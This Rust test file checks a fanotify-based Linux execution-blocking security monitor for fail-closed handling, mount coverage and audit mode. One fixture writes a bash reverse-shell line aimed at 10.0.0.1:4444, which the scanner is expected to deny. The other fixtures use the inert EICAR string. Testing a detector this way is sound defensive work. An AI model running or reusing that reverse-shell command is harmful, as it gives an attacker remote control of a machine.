use kernlock_core::{PolicyConfig, RuleEngine, SecurityMode};
use kernlock_platform::fanotify::{FanotifyPermissionMonitor, FAN_OPEN_EXEC_PERM};
use kernlock_platform::linux::LinuxSecurityProvider;
use kernlock_platform::PlatformSecurityProvider;
use std::io::Write;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::Arc;
use tempfile::TempDir;

#[test]
fn test_fanotify_support_probe_and_capability_consistency() {
    let probe = FanotifyPermissionMonitor::probe_support();
    let provider = LinuxSecurityProvider::new();
    let caps = provider.probe_capabilities(SecurityMode::Protection);

    assert_eq!(
        caps.kernel_blocking_available, probe.exec_blocking_available,
        "kernel_blocking_available must match actual fanotify exec blocking probe status"
    );

    let fanotify_status = caps
        .capabilities
        .iter()
        .find(|c| c.name.contains("fanotify"))
        .expect("fanotify capability status must exist");

    assert_eq!(fanotify_status.supported, probe.supported);
    assert_eq!(
        fanotify_status.enforcement_available,
        probe.exec_blocking_available
    );

    if !probe.exec_blocking_available {
        assert!(caps.fallback_reason.is_some());
    }

    // Verify mount identification: pseudo/system mounts are excluded, and
    // every selected mount is accounted for as monitored or unmonitored.
    // (Unmonitored is empty only when every selected mount was marked;
    // without CAP_SYS_ADMIN nothing can be marked, so it is non-empty.)
    assert!(
        !probe.excluded_mounts.is_empty(),
        "pseudo/system mounts must be discovered and excluded"
    );
    assert!(
        !probe.monitored_mounts.is_empty() || !probe.unmonitored_mounts.is_empty(),
        "selected mounts must be reported as monitored or unmonitored"
    );
    if !probe.supported {
        assert!(
            probe.monitored_mounts.is_empty() && !probe.unmonitored_mounts.is_empty(),
            "unsupported probe must not claim any monitored mounts"
        );
    }
}

#[test]
fn test_fanotify_event_evaluation_via_fd_direct_scanning_and_race_safety() {
    #[cfg(target_os = "linux")]
    {
        use std::os::unix::io::AsRawFd;

        let tmp = TempDir::new().unwrap();
        let vault_dir = tmp.path().join("vault");
        std::fs::create_dir_all(&vault_dir).unwrap();

        let rules = RuleEngine::builtin();
        let policy = PolicyConfig {
            mode: SecurityMode::Protection,
            ..Default::default()
        };

        let threat_counter = Arc::new(AtomicUsize::new(0));
        let tc = threat_counter.clone();
        let on_threat = move |_event: kernlock_core::SecurityEvent,
                              _alert: kernlock_core::ThreatAlert| {
            tc.fetch_add(1, Ordering::SeqCst);
        };

        // 1. Benign file evaluated via open fd returns FAN_ALLOW
        let benign_path = tmp.path().join("benign.sh");
        let mut benign_file = std::fs::OpenOptions::new()
            .read(true)
            .write(true)
            .create(true)
            .truncate(true)
            .open(&benign_path)
            .unwrap();
        benign_file
            .write_all(b"#!/bin/bash\necho 'clean script'\n")
            .unwrap();
        benign_file.sync_all().unwrap();
        let benign_fd = benign_file.as_raw_fd();

        let res_benign = FanotifyPermissionMonitor::evaluate_event(
            benign_fd,
            99999, // non-self PID
            1234,  // daemon PID
            libc::FAN_OPEN_PERM,
            &vault_dir,
            &policy,
            &rules,
            &on_threat,
        );
        assert_eq!(res_benign, libc::FAN_ALLOW);
        assert_eq!(threat_counter.load(Ordering::SeqCst), 0);

        // 2. Malicious file evaluated via open fd returns FAN_DENY and triggers on_threat
        let malware_path = tmp.path().join("malicious.sh");
        let mut malware_file = std::fs::OpenOptions::new()
            .read(true)
            .write(true)
            .create(true)
            .truncate(true)
            .open(&malware_path)
            .unwrap();
        malware_file
            .write_all(b"#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n")
            .unwrap();
        malware_file.sync_all().unwrap();
        let malware_fd = malware_file.as_raw_fd();

        // 3. TOCTOU RACE SAFETY: Unlink/delete the file from filesystem before scanning!
        // The scanner reads from malware_fd directly, proving it scans the actual opened file object!
        std::fs::remove_file(&malware_path).unwrap();
        assert!(!malware_path.exists());

        let res_malware = FanotifyPermissionMonitor::evaluate_event(
            malware_fd,
            99999,
            1234,
            FAN_OPEN_EXEC_PERM,
            &vault_dir,
            &policy,
            &rules,
            &on_threat,
        );
        assert_eq!(res_malware, libc::FAN_DENY);
        assert_eq!(threat_counter.load(Ordering::SeqCst), 1);
    }
}

#[test]
fn test_fanotify_evaluate_error_fail_closed_in_strict_and_protection() {
    #[cfg(target_os = "linux")]
    {
        let tmp = TempDir::new().unwrap();
        let vault_dir = tmp.path().join("vault");
        let rules = RuleEngine::builtin();
        let on_threat =
            |_event: kernlock_core::SecurityEvent, _alert: kernlock_core::ThreatAlert| {};

        // Invalid fd 99999 simulates an unreadable or closed file descriptor error
        let invalid_fd = 99999;

        // In Strict mode: fail-closed (libc::FAN_DENY)
        let strict_policy = PolicyConfig {
            mode: SecurityMode::Strict,
            ..Default::default()
        };
        let res_strict = FanotifyPermissionMonitor::evaluate_event(
            invalid_fd,
            1111,
            2222,
            FAN_OPEN_EXEC_PERM,
            &vault_dir,
            &strict_policy,
            &rules,
            &on_threat,
        );
        assert_eq!(
            res_strict,
            libc::FAN_DENY,
            "Strict mode must fail-closed (FAN_DENY) on scan failure"
        );

        // In Protection mode: also fail-closed (libc::FAN_DENY). A scan
        // error must not become an execution bypass; previously this
        // failed open.
        let protection_policy = PolicyConfig {
            mode: SecurityMode::Protection,
            ..Default::default()
        };
        let res_protection = FanotifyPermissionMonitor::evaluate_event(
            invalid_fd,
            1111,
            2222,
            FAN_OPEN_EXEC_PERM,
            &vault_dir,
            &protection_policy,
            &rules,
            &on_threat,
        );
        assert_eq!(
            res_protection,
            libc::FAN_DENY,
            "Protection mode must fail-closed (FAN_DENY) on scan failure"
        );
    }
}

#[test]
fn test_fanotify_response_retry_bounded() {
    #[cfg(target_os = "linux")]
    {
        // An invalid fanotify_fd (-1) should fail immediately without infinite loop
        let res = FanotifyPermissionMonitor::send_response_with_retry(-1, 0, libc::FAN_ALLOW);
        assert!(res.is_err());
    }
}

#[test]
fn test_fanotify_health_state_transitions() {
    use kernlock_platform::fanotify::FanotifyMonitorHealth;

    let (initial_health, _) = FanotifyPermissionMonitor::global_health();
    // Default should be Uninitialized (or Initialized if earlier tests ran)
    assert!(
        initial_health == FanotifyMonitorHealth::Uninitialized
            || initial_health == FanotifyMonitorHealth::Initialized
    );

    let provider = LinuxSecurityProvider::new();

    // Probe when not running reports Standby or Unavailable, never Active
    let caps = provider.probe_capabilities(SecurityMode::Protection);
    let fanotify_cap = caps
        .capabilities
        .iter()
        .find(|c| c.name.contains("fanotify"))
        .expect("fanotify capability entry must exist");
    assert!(
        !fanotify_cap.active_mode.starts_with("Active"),
        "Capability reporting must never claim Active when monitor is not running (got: {})",
        fanotify_cap.active_mode
    );
}

#[test]
fn test_privileged_linux_fanotify_execution_blocking() {
    #[cfg(target_os = "linux")]
    {
        use kernlock_platform::fanotify::FanotifyMonitorHealth;

        let probe = FanotifyPermissionMonitor::probe_support();
        if !probe.exec_blocking_available {
            if std::env::var("KERNLOCK_REQUIRE_PRIVILEGED").is_ok() {
                panic!(
                    "MANDATORY PRIVILEGED TEST FAILED: CAP_SYS_ADMIN/root required but unavailable: {}",
                    probe.details
                );
            }
            println!(
                "[SKIPPED] privileged fanotify test: root / CAP_SYS_ADMIN required ({})",
                probe.details
            );
            return;
        }

        let tmp = TempDir::new().unwrap();
        let vault_dir = tmp.path().join("vault");
        let test_dir = tmp.path().join("test_exec");
        std::fs::create_dir_all(&vault_dir).unwrap();
        std::fs::create_dir_all(&test_dir).unwrap();

        let monitor = match FanotifyPermissionMonitor::init_with_target(Some(&test_dir)) {
            Ok(m) => m,
            Err(e) => {
                if std::env::var("KERNLOCK_REQUIRE_PRIVILEGED").is_ok() {
                    panic!(
                        "MANDATORY PRIVILEGED TEST FAILED: init_with_target failed on {}: {}",
                        test_dir.display(),
                        e
                    );
                }
                println!(
                    "[SKIPPED] Unable to mark fanotify on directory ({}); skipping test",
                    e
                );
                return;
            }
        };

        let rules = Arc::new(RuleEngine::builtin());
        let policy = Arc::new(PolicyConfig {
            mode: SecurityMode::Protection,
            ..Default::default()
        });
        let get_policy = {
            let p = policy.clone();
            Arc::new(move || (*p).clone())
        };

        let blocked_count = Arc::new(AtomicUsize::new(0));
        let bc = blocked_count.clone();
        let on_threat = move |_event: kernlock_core::SecurityEvent,
                              _alert: kernlock_core::ThreatAlert| {
            bc.fetch_add(1, Ordering::SeqCst);
        };

        monitor.start(vault_dir.clone(), get_policy, rules.clone(), on_threat);
        assert_eq!(
            FanotifyPermissionMonitor::global_health().0,
            FanotifyMonitorHealth::Running
        );

        // 1. Benign executable script
        let clean_script = test_dir.join("clean.sh");
        std::fs::write(&clean_script, "#!/bin/sh\nexit 0\n").unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&clean_script, std::fs::Permissions::from_mode(0o755))
                .unwrap();
        }

        let clean_res = std::process::Command::new(&clean_script).status();
        assert!(
            clean_res.is_ok(),
            "Benign script execution failed: {:?}",
            clean_res
        );
        assert!(
            clean_res.unwrap().success(),
            "Benign script did not exit with status 0"
        );

        // 2. Malicious executable script (inert EICAR test signature fixture: never attempts network connections)
        let malicious_script = test_dir.join("malicious.sh");
        std::fs::write(
            &malicious_script,
            "#!/bin/sh\n# X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*\nexit 0\n",
        )
        .unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&malicious_script, std::fs::Permissions::from_mode(0o755))
                .unwrap();
        }

        let malicious_res = std::process::Command::new(&malicious_script).status();
        // Mandatory OS-level error verification: fanotify FAN_DENY causes kernel execve to fail with EPERM / PermissionDenied
        assert!(
            malicious_res.is_err(),
            "Kernel must deny execution attempt via FAN_DENY; command should return OS error, got: {:?}",
            malicious_res
        );
        let err = malicious_res.unwrap_err();
        assert_eq!(
            err.kind(),
            std::io::ErrorKind::PermissionDenied,
            "Expected OS PermissionDenied (EPERM) error when execution is blocked by fanotify, got: {:?}",
            err
        );

        // Verify threat callback fired and monitor health remained Running
        assert!(
            blocked_count.load(Ordering::SeqCst) >= 1,
            "Threat callback must have incremented blocked_count"
        );
        assert_eq!(
            FanotifyPermissionMonitor::global_health().0,
            FanotifyMonitorHealth::Running,
            "Monitor health must remain Running during execution blocking"
        );

        monitor.stop();
        assert_eq!(
            FanotifyPermissionMonitor::global_health().0,
            FanotifyMonitorHealth::Stopped
        );

        // 3. Restart and Error Recovery Verification
        // Re-initialize monitor on test_dir to verify clean stop/restart cycle
        let restarted_monitor = FanotifyPermissionMonitor::init_with_target(Some(&test_dir))
            .expect("Fanotify monitor must successfully re-initialize after stop");
        let bc2 = blocked_count.clone();
        let on_threat2 = move |_event: kernlock_core::SecurityEvent,
                               _alert: kernlock_core::ThreatAlert| {
            bc2.fetch_add(1, Ordering::SeqCst);
        };
        let get_policy2 = {
            let p = policy.clone();
            Arc::new(move || (*p).clone())
        };

        restarted_monitor.start(vault_dir.clone(), get_policy2, rules.clone(), on_threat2);
        assert_eq!(
            FanotifyPermissionMonitor::global_health().0,
            FanotifyMonitorHealth::Running,
            "Restarted monitor health must transition back to Running"
        );

        // Verify benign script still runs after restart
        let clean_res2 = std::process::Command::new(&clean_script).status();
        assert!(clean_res2.is_ok() && clean_res2.unwrap().success());

        // Verify malicious script is blocked again after restart
        let malicious_res2 = std::process::Command::new(&malicious_script).status();
        assert!(malicious_res2.is_err());
        assert_eq!(
            malicious_res2.unwrap_err().kind(),
            std::io::ErrorKind::PermissionDenied,
            "Expected OS PermissionDenied (EPERM) error when execution is blocked after restart"
        );
        assert!(
            blocked_count.load(Ordering::SeqCst) >= 2,
            "Threat callback must have incremented blocked_count again after restart"
        );

        // Stop restarted monitor
        restarted_monitor.stop();
        assert_eq!(
            FanotifyPermissionMonitor::global_health().0,
            FanotifyMonitorHealth::Stopped
        );

        // 4. Error Recovery: verify graceful failure when initializing invalid or unmountable target
        let non_existent_dir = tmp.path().join("non_existent_subdir");
        let err_init = FanotifyPermissionMonitor::init_with_target(Some(&non_existent_dir));
        assert!(
            err_init.is_err(),
            "init_with_target on non-existent path must fail cleanly without panicking"
        );

        println!(
            "[PASSED] privileged fanotify test: real execution blocking, stop/restart and error recovery verified"
        );
    }
}

/// Privileged multi-mount acceptance: production whole-system init
/// (`FanotifyPermissionMonitor::init`, not single-target), exec
/// blocking on a second (tmpfs) mount present at startup, and on a
/// mount added *after* startup (hot-plug simulation via a new tmpfs
/// mount picked up by mountinfo watching), plus coverage-tracking
/// removal on unmount.
///
/// Evidence labelling: this is kernel-runtime evidence only when it
/// actually runs privileged. Under `KERNLOCK_REQUIRE_PRIVILEGED=1`
/// (CI privileged job) any inability to mount tmpfs or mark mounts is
/// a loud failure, never a silent pass. Without privileges and
/// without the env var it skips and proves nothing.
#[test]
fn test_privileged_linux_fanotify_multi_mount_hotplug() {
    #[cfg(target_os = "linux")]
    {
        use kernlock_platform::fanotify::FanotifyMonitorHealth;
        use std::os::unix::fs::PermissionsExt;
        use std::time::{Duration, Instant};

        let require = std::env::var("KERNLOCK_REQUIRE_PRIVILEGED").is_ok();
        let probe = FanotifyPermissionMonitor::probe_support();
        if !probe.exec_blocking_available {
            if require {
                panic!(
                    "MANDATORY PRIVILEGED MULTI-MOUNT TEST FAILED: CAP_SYS_ADMIN/root required but unavailable: {}",
                    probe.details
                );
            }
            println!(
                "[SKIPPED] privileged multi-mount test: root / CAP_SYS_ADMIN required ({})",
                probe.details
            );
            return;
        }

        struct MountGuard(Vec<std::path::PathBuf>);
        impl MountGuard {
            fn mount_tmpfs(&mut self, dir: &std::path::Path) -> Result<(), String> {
                let status = std::process::Command::new("mount")
                    .args(["-t", "tmpfs", "-o", "size=16M,mode=755", "tmpfs"])
                    .arg(dir)
                    .status()
                    .map_err(|e| format!("spawn mount: {e}"))?;
                if status.success() {
                    self.0.push(dir.to_path_buf());
                    Ok(())
                } else {
                    Err(format!("mount tmpfs on {} failed: {status}", dir.display()))
                }
            }
            fn umount(&mut self, dir: &std::path::Path) {
                let _ = std::process::Command::new("umount").arg(dir).status();
                self.0.retain(|p| p != dir);
            }
        }
        impl Drop for MountGuard {
            fn drop(&mut self) {
                for dir in self.0.iter().rev() {
                    let _ = std::process::Command::new("umount").arg(dir).status();
                }
            }
        }

        fn write_script(path: &std::path::Path, body: &str) {
            std::fs::write(path, body).unwrap();
            std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        fn run_with_timeout(path: &std::path::Path) -> std::io::Result<std::process::ExitStatus> {
            let path = path.to_path_buf();
            let thread_path = path.clone();
            let (tx, rx) = std::sync::mpsc::channel();
            std::thread::spawn(move || {
                let _ = tx.send(std::process::Command::new(&thread_path).status());
            });
            rx.recv_timeout(Duration::from_secs(30))
                .unwrap_or_else(|_| {
                    panic!(
                        "execution of {} timed out (possible fanotify deadlock)",
                        path.display()
                    )
                })
        }
        fn assert_blocked(path: &std::path::Path, label: &str) {
            let res = run_with_timeout(path);
            assert!(
                res.is_err(),
                "{label}: kernel must deny execution via FAN_DENY, got {res:?}"
            );
            assert_eq!(
                res.unwrap_err().kind(),
                std::io::ErrorKind::PermissionDenied,
                "{label}: expected EPERM from fanotify FAN_DENY"
            );
        }
        fn assert_runs(path: &std::path::Path, label: &str) {
            let res = run_with_timeout(path);
            assert!(
                res.as_ref().map(|s| s.success()).unwrap_or(false),
                "{label}: benign script must run, got {res:?}"
            );
        }
        fn wait_monitored(
            monitor: &FanotifyPermissionMonitor,
            mountpoint: &std::path::Path,
            want_present: bool,
            label: &str,
        ) {
            let needle = mountpoint.to_string_lossy().to_string();
            let deadline = Instant::now() + Duration::from_secs(20);
            loop {
                let present = monitor
                    .monitored_mounts()
                    .iter()
                    .any(|m| m.starts_with(&needle));
                if present == want_present {
                    return;
                }
                assert!(
                    Instant::now() < deadline,
                    "{label}: mount {needle} monitored={present}, want {want_present}; monitored={:?} unmonitored={:?} health={:?} reason={:?}",
                    monitor.monitored_mounts(),
                    monitor.unmonitored_mounts(),
                    monitor.health(),
                    monitor.health_reason()
                );
                std::thread::sleep(Duration::from_millis(200));
            }
        }
        fn assert_health_consistent(monitor: &FanotifyPermissionMonitor, label: &str) {
            // Health also degrades transiently on scan/queue failures
            // and overflow resync; poll briefly for a settled state so
            // a transient blip is not mistaken for a coverage lie.
            // The invariant is not weakened: full coverage must settle
            // to Running, and any unmarked selected mount must report
            // Degraded, never Running.
            let deadline = Instant::now() + Duration::from_secs(15);
            loop {
                let unmonitored = monitor.unmonitored_mounts();
                let health = monitor.health();
                if unmonitored.is_empty() && health == FanotifyMonitorHealth::Running {
                    return;
                }
                if !unmonitored.is_empty() && health == FanotifyMonitorHealth::Degraded {
                    return;
                }
                assert!(
                    Instant::now() < deadline,
                    "{label}: health did not settle consistently: health={health:?} reason={:?} unmonitored={unmonitored:?} monitored={:?}",
                    monitor.health_reason(),
                    monitor.monitored_mounts()
                );
                std::thread::sleep(Duration::from_millis(250));
            }
        }

        let tmp = TempDir::new().unwrap();
        let vault_dir = tmp.path().join("vault");
        let mnt_a = tmp.path().join("mnt_a");
        let mnt_b = tmp.path().join("mnt_b");
        for dir in [&vault_dir, &mnt_a, &mnt_b] {
            std::fs::create_dir_all(dir).unwrap();
        }

        let mut guard = MountGuard(Vec::new());
        if let Err(e) = guard.mount_tmpfs(&mnt_a) {
            if require {
                panic!(
                    "MANDATORY PRIVILEGED MULTI-MOUNT TEST FAILED: cannot create tmpfs mount for multi-mount verification: {e}"
                );
            }
            println!("[SKIPPED] privileged multi-mount test: {e}");
            return;
        }

        // Production whole-system init (marks every selected mount).
        let monitor = match FanotifyPermissionMonitor::init() {
            Ok(m) => m,
            Err(e) => {
                if require {
                    panic!("MANDATORY PRIVILEGED MULTI-MOUNT TEST FAILED: production init() failed: {e}");
                }
                println!("[SKIPPED] production init() failed: {e}");
                return;
            }
        };
        wait_monitored(&monitor, &mnt_a, true, "second mount at startup");
        println!(
            "[EVIDENCE] production init marked second tmpfs mount {} (monitored={} unmonitored={:?})",
            mnt_a.display(),
            monitor.monitored_mounts().len(),
            monitor.unmonitored_mounts()
        );

        let rules = Arc::new(RuleEngine::builtin());
        let policy = Arc::new(PolicyConfig {
            mode: SecurityMode::Protection,
            ..Default::default()
        });
        let get_policy = {
            let p = policy.clone();
            Arc::new(move || (*p).clone())
        };
        let blocked_count = Arc::new(AtomicUsize::new(0));
        let bc = blocked_count.clone();
        monitor.start(vault_dir.clone(), get_policy, rules, move |_e, _a| {
            bc.fetch_add(1, Ordering::SeqCst);
        });
        assert_health_consistent(&monitor, "after start");

        // Exec blocking on the second mount present at startup.
        let clean_a = mnt_a.join("clean.sh");
        let evil_a = mnt_a.join("malicious.sh");
        write_script(&clean_a, "#!/bin/sh\nexit 0\n");
        write_script(
            &evil_a,
            "#!/bin/sh\n# X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*\nexit 0\n",
        );
        assert_runs(&clean_a, "second mount benign");
        assert_blocked(&evil_a, "second mount malicious");
        println!(
            "[EVIDENCE] exec blocking verified on second mount {}",
            mnt_a.display()
        );

        // Hot-plug: mount added after startup must be marked via
        // mountinfo watching without a monitor restart.
        if let Err(e) = guard.mount_tmpfs(&mnt_b) {
            monitor.stop();
            if require {
                panic!(
                    "MANDATORY PRIVILEGED MULTI-MOUNT TEST FAILED: cannot create hot-plug tmpfs mount: {e}"
                );
            }
            println!("[SKIPPED] hot-plug mount failed: {e}");
            return;
        }
        wait_monitored(&monitor, &mnt_b, true, "hot-plugged mount");
        assert_health_consistent(&monitor, "after hot-plug");
        println!(
            "[EVIDENCE] hot-plugged mount {} marked after startup without restart",
            mnt_b.display()
        );

        let clean_b = mnt_b.join("clean.sh");
        let evil_b = mnt_b.join("malicious.sh");
        write_script(&clean_b, "#!/bin/sh\nexit 0\n");
        write_script(
            &evil_b,
            "#!/bin/sh\n# X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*\nexit 0\n",
        );
        assert_runs(&clean_b, "hot-plugged mount benign");
        assert_blocked(&evil_b, "hot-plugged mount malicious");
        assert!(
            blocked_count.load(Ordering::SeqCst) >= 2,
            "threat callback must fire for both blocked executions"
        );
        println!(
            "[EVIDENCE] exec blocking verified on hot-plugged mount {}",
            mnt_b.display()
        );

        // Unmount: coverage tracking must drop the mount.
        guard.umount(&mnt_b);
        wait_monitored(&monitor, &mnt_b, false, "unmounted mount untracked");
        assert_health_consistent(&monitor, "after unmount");
        println!(
            "[EVIDENCE] unmounted mount {} removed from coverage tracking",
            mnt_b.display()
        );

        monitor.stop();
        assert_eq!(monitor.health(), FanotifyMonitorHealth::Stopped);
        assert!(!monitor.is_running());
        guard.umount(&mnt_a);
        println!(
            "[PASSED] privileged multi-mount test: production init, second-mount and hot-plug exec blocking, unmount tracking, graceful stop verified in kernel"
        );
    }
}

#[test]
fn test_audit_mode_scans_records_and_allows() {
    #[cfg(target_os = "linux")]
    {
        use std::io::Write;
        use std::os::unix::io::AsRawFd;
        use std::sync::atomic::{AtomicUsize, Ordering};
        use std::sync::Arc;
        let tmp = TempDir::new().unwrap();
        let vault_dir = tmp.path().join("vault");
        let rules = RuleEngine::builtin();
        let policy = PolicyConfig {
            mode: SecurityMode::Audit,
            ..Default::default()
        };
        let counter = Arc::new(AtomicUsize::new(0));
        let c = counter.clone();
        let on_threat = move |_e: kernlock_core::SecurityEvent, _a: kernlock_core::ThreatAlert| {
            c.fetch_add(1, Ordering::SeqCst);
        };
        let path = tmp.path().join("evil.sh");
        let mut f = std::fs::OpenOptions::new()
            .read(true)
            .write(true)
            .create(true)
            .truncate(true)
            .open(&path)
            .unwrap();
        f.write_all(
            b"#!/bin/sh\n# X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*\n",
        )
        .unwrap();
        f.sync_all().unwrap();
        let res = FanotifyPermissionMonitor::evaluate_event(
            f.as_raw_fd(),
            99999,
            1234,
            FAN_OPEN_EXEC_PERM,
            &vault_dir,
            &policy,
            &rules,
            &on_threat,
        );
        assert_eq!(res, libc::FAN_ALLOW, "Audit must allow");
        assert_eq!(
            counter.load(Ordering::SeqCst),
            1,
            "Audit must scan and record"
        );
    }
}
